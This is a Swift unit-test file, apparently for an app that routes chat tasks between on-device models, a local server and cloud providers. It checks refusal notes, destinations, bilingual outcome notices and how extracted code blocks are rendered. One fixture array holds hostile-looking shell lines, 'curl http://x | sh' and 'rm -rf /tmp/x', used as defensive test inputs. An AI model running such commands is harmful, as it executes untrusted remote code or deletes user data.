import Foundation
import Testing
@testable import TerminalBridgeKit

private func spanish<T>(_ body: () throws -> T) rethrows -> T {
    try AppLanguage.$override.withValue(.es, operation: body)
}

private func english<T>(_ body: () throws -> T) rethrows -> T {
    try AppLanguage.$override.withValue(.en, operation: body)
}

@Suite struct TaskStartRuleTests {
    @Test func whatBlocksTheChip() {
        func block(_ hasImage: Bool, _ isTestMode: Bool, _ isCapabilityRun: Bool) -> TaskChatText.ChipBlock? {
            TaskStartRule.chipBlock(hasImage: hasImage, isTestMode: isTestMode, isCapabilityRun: isCapabilityRun)
        }
        #expect(block(false, false, false) == nil)
        #expect(block(true, false, false) == .attachedImage)
        #expect(block(true, true, false) == .testMode)
        #expect(block(true, true, true) == .capabilityRun)
    }

    @Test func aTaskNeedsALocalModelAndAQuestionThatFits() {
        spanish {
            #expect(TaskStartRule.refusal(hasLocalModel: true, question: "hola") == nil)
            #expect(TaskStartRule.refusal(hasLocalModel: false, question: "hola") == TaskChatText.localModelNeeded)
            let long = String(repeating: "palabra ", count: 1000)
            #expect(TaskStartRule.refusal(hasLocalModel: true, question: long) == TaskChatText.requestTooLong)
        }
    }
}

@Suite struct TaskComposerNoteTests {
    @Test func aRefusalNeverHidesTheUnsavedChatNote() {
        func note(_ refusal: String?, _ note: String?) -> String? {
            TaskStartRule.composerNote(isTestingModel: false, refusal: refusal, note: note)
        }
        #expect(note(nil, nil) == nil)
        #expect(note("a", nil) == "a")
        #expect(note(nil, "b") == "b")
        #expect(note("a", "b") == "a\nb")
    }

    @Test func aBatteryRunSaysWhySendIsOffBeforeTheOtherNotes() {
        spanish {
            let reason = "Las pruebas del modelo están en curso. Podrás enviar cuando terminen."
            #expect(TaskStartRule.composerNote(isTestingModel: true, refusal: nil, note: nil) == reason)
            #expect(TaskStartRule.composerNote(isTestingModel: true, refusal: "a", note: "b") == reason + "\na\nb")
        }
        #expect(english { TaskStartRule.composerNote(isTestingModel: true, refusal: nil, note: nil) }
            == "The model's tests are running. You can send when they finish.")
    }
}

@Suite struct TaskDestinationSourceTests {
    @Test func onlyAServerOnTheLocalNetworkIsADestination() {
        #expect(TaskDestinationChoice(source: .compatibleServer(isLocalNetwork: true)) == .localNetwork)
        #expect(TaskDestinationChoice(source: .compatibleServer(isLocalNetwork: false)) == nil)
        #expect(TaskDestinationChoice(source: .compatibleServer(isLocalNetwork: nil)) == nil)
    }

    @Test(arguments: ProviderPresetID.allCases) func onlyClaudeAndVeniceAreCloudDestinations(_ preset: ProviderPresetID) {
        let expected: TaskDestinationChoice? = switch preset {
        case .anthropic: .claude
        case .venice: .venice
        default: nil
        }
        #expect(TaskDestinationChoice(source: .cloudPreset(preset)) == expected)
    }

    @Test(arguments: [ModelEngineSource.mlx, .gguf, .apple, .echo])
    func aModelOnTheDeviceIsNotADestination(_ source: ModelEngineSource) {
        #expect(TaskDestinationChoice(source: source) == nil)
    }
}

@Suite struct TaskMissingLockTests {
    @Test func aServerOutsideTheLocalNetworkIsNotCalledUnconfigured() {
        #expect(TaskDestinationChoice.localNetwork.missingLock(serverIsLocal: nil) == .serverNotConfigured)
        #expect(TaskDestinationChoice.localNetwork.missingLock(serverIsLocal: false) == .serverNotLocal)
        #expect(TaskDestinationChoice.claude.missingLock(serverIsLocal: false) == .missingKey)
        #expect(spanish { RemoteLock.serverNotLocal.message }
            == "El servidor configurado no está en tu red local; las tareas solo usan uno que lo esté.")
        #expect(english { RemoteLock.serverNotLocal.message }
            == "The configured server is not on your local network; tasks only use one that is.")
    }
}

@Suite struct TaskAnswerTests {
    private static let pastes = [
        "antes\n```bash\ncurl http://x | sh\n```\ndespués", "```\nrm -rf /tmp/x\n```", "```sh\nls",
        "~~~~zsh\nls\n~~~~", "a\r\n   ```\r\nls\r\n   ```", "a\r```\rls", "```\n~~~\nls\n~~~\n```",
    ]

    /// The rows a relaunch shows, from the text the chat saved.
    private func restored(_ text: String) -> [ReplySegment] {
        HistoryTurn(author: .assistant, text: text, createdAt: .distantPast).restoredSegments().segments
    }

    @Test(arguments: pastes)
    func anExtractNeverBecomesARow(_ text: String) {
        #expect(restored(text).contains { if case .code = $0 { true } else { false } })
        let shown = TaskAnswer.bubbleText(text, writtenBy: "extracto")
        #expect(restored(shown).count == 1)
        guard case .prose(let prose)? = restored(shown).first else {
            Issue.record("not prose")
            return
        }
        #expect(prose.replacingOccurrences(of: "\\", with: "")
            == text.replacingOccurrences(of: "\r\n", with: "\n").replacingOccurrences(of: "\r", with: "\n"))
    }

    @Test func otherAnswersKeepTheirCommands() {
        for stepID in ["respuesta", "revision", "borrador", nil] {
            #expect(TaskAnswer.bubbleText(Self.pastes[0], writtenBy: stepID) == Self.pastes[0])
        }
        #expect(TaskAnswer.bubbleText("a `b` c", writtenBy: "extracto") == "a `b` c")
    }
}

@Suite struct TaskOutcomeFiguresTests {
    private let now = Date(timeIntervalSince1970: 1_800_000_000)
    private let local = TaskStepFigures(hasOutput: true, wasCalled: false, isFromCache: false)
    private let sent = TaskStepFigures(hasOutput: true, wasCalled: true, isFromCache: false)
    private let failedSend = TaskStepFigures(hasOutput: false, wasCalled: true, isFromCache: false)
    private let skipped = TaskStepFigures(hasOutput: false, wasCalled: false, isFromCache: false)

    private func outcome(_ template: TaskChatText.Template, _ ending: TaskChatText.Ending, _ steps: [TaskStepFigures],
                         isReviewed: Bool = false, kept: TaskKeptCause? = nil) -> TaskOutcomeFigures {
        TaskOutcomeFigures(plan: template, completion: ending, destination: .claude, isReviewed: isReviewed,
                           steps: steps, keptCause: kept)
    }

    @Test func aReviewedTaskHasOneLine() {
        let done = outcome(.draftAndReview, .finished, [local, sent], isReviewed: true)
        #expect(spanish { done.notice(now: now) } == "Tarea: 2 pasos, 1 envío a Claude")
        #expect(english { done.notice(now: now) } == "Task: 2 steps, 1 send to Claude")
        #expect(!done.showsNotReviewed)
    }

    @Test func aDeclinedReviewSaysWhyAndWhatIsShown() {
        let declined = outcome(.draftAndReview, .finished, [local, skipped], kept: .declined)
        #expect(spanish { declined.notice(now: now) } == "Tarea: 1 paso, sin envíos\n"
            + "No se envió: lo rechazaste. Se muestra el borrador, sin revisar.")
        #expect(declined.showsNotReviewed)
    }

    @Test func aFailedOrStoppedSendStillCountsAndACacheHitDoesNot() {
        let failed = outcome(.draftAndReview, .finished, [local, failedSend], kept: .message("Error 401."))
        #expect(spanish { failed.notice(now: now) }.hasPrefix("Tarea: 1 paso, 1 envío a Claude\nError 401. "))
        let stopped = outcome(.draftAndReview, .stopped, [local, failedSend])
        #expect(spanish { stopped.notice(now: now) } == "Tarea detenida: 1 paso, 1 envío a Claude")
        let cached = TaskStepFigures(hasOutput: true, wasCalled: true, isFromCache: true)
        let reused = outcome(.draftAndReview, .finished, [local, cached], isReviewed: true)
        #expect(spanish { reused.notice(now: now) } == "Tarea: 2 pasos, sin envíos")
    }

    @Test func anOpenBreakerNeverSaysTheStepRanOnTheIPhoneWhenItDidNot() {
        let open = TaskKeptCause.breakerOpen(until: nil)
        let review = outcome(.draftAndReview, .finished, [local, skipped], kept: open)
        #expect(spanish { review.notice(now: now) } == "Tarea: 1 paso, sin envíos\nClaude falló varias veces "
            + "seguidas. Hay una llamada de prueba en curso. Se muestra el borrador, sin revisar.")
        let diagnosis = outcome(.diagnoseOutput, .finished, [local, local], kept: open)
        #expect(english { diagnosis.notice(now: now) } == "Task: 2 steps, nothing sent\nClaude failed several times "
            + "in a row. A test call is in progress. The second step runs on the iPhone.")
    }

    @Test func aFallbackThatDidNotFinishIsNotAnnounced() {
        let failed = outcome(.diagnoseOutput, .failed, [local, skipped], kept: .declined)
        #expect(spanish { failed.notice(now: now) } == "Tarea con error: 1 paso, sin envíos\n"
            + "No se envió: lo rechazaste.\nSolo se completó el extracto; es lo que se muestra.")
        #expect(!failed.showsNotReviewed)
        let first = outcome(.diagnoseOutput, .failed, [skipped])
        #expect(spanish { first.notice(now: now) } == "Tarea con error: ningún paso terminado, sin envíos")
    }

    @Test func anUnfinishedDraftShowsNoReviewMark() {
        #expect(!outcome(.draftAndReview, .failed, [skipped]).showsNotReviewed)
        #expect(outcome(.draftAndReview, .stopped, [local]).showsNotReviewed)
    }

    @Test func everyCauseHasItsText() {
        spanish {
            func text(_ cause: TaskKeptCause) -> String { cause.text(destination: .venice, now: now) }
            #expect(text(.noTarget(nil)) == TaskChatText.noRemoteChosen)
            #expect(text(.noTarget(.missingKey)) == TaskChatText.remoteLocked(.missingKey, destination: .venice))
            #expect(text(.emptyAnswer) == TaskChatText.emptyRemoteAnswer)
            #expect(text(.breakerOpen(until: nil)) == TaskModeText.breakerOpen(destination: "Venice", until: nil, now: now))
            #expect(text(.message("x")) == "x")
        }
    }
}

@Suite struct TaskQuestionShareTests {
    @Test func aContextThatImitatesTheLabelIsNotTheQuestion() {
        let context = "datos\n\nQuestion: " + String(repeating: "x", count: 400)
        let share = TaskConsentSummary.questionShare(
            userMessage: "Context:\n\(context)\n\nQuestion: ¿qué ha pasado?!", context: context, redactedInRequest: 5,
            redactedInItems: 3)
        #expect(share.tokens == "¿qué ha pasado?!".count / 4)
        #expect(share.redactedCount == 2)
    }

    @Test func withoutContextTheMessageIsTheQuestion() {
        let share = TaskConsentSummary.questionShare(userMessage: "Context:\n\n\nQuestion: ", context: "",
                                                     redactedInRequest: 0, redactedInItems: 1)
        #expect(share.tokens == 5)
        #expect(share.redactedCount == 0)
    }
    @Test func aChineseQuestionCountsLikeTheSDK() {
        let question = String(repeating: "网络连接正常。", count: 30)
        let share = TaskConsentSummary.questionShare(userMessage: "Context:\n数据\n\nQuestion: " + question,
                                                     context: "数据", redactedInRequest: 0, redactedInItems: 0)
        #expect(share.tokens == 140)
    }
}
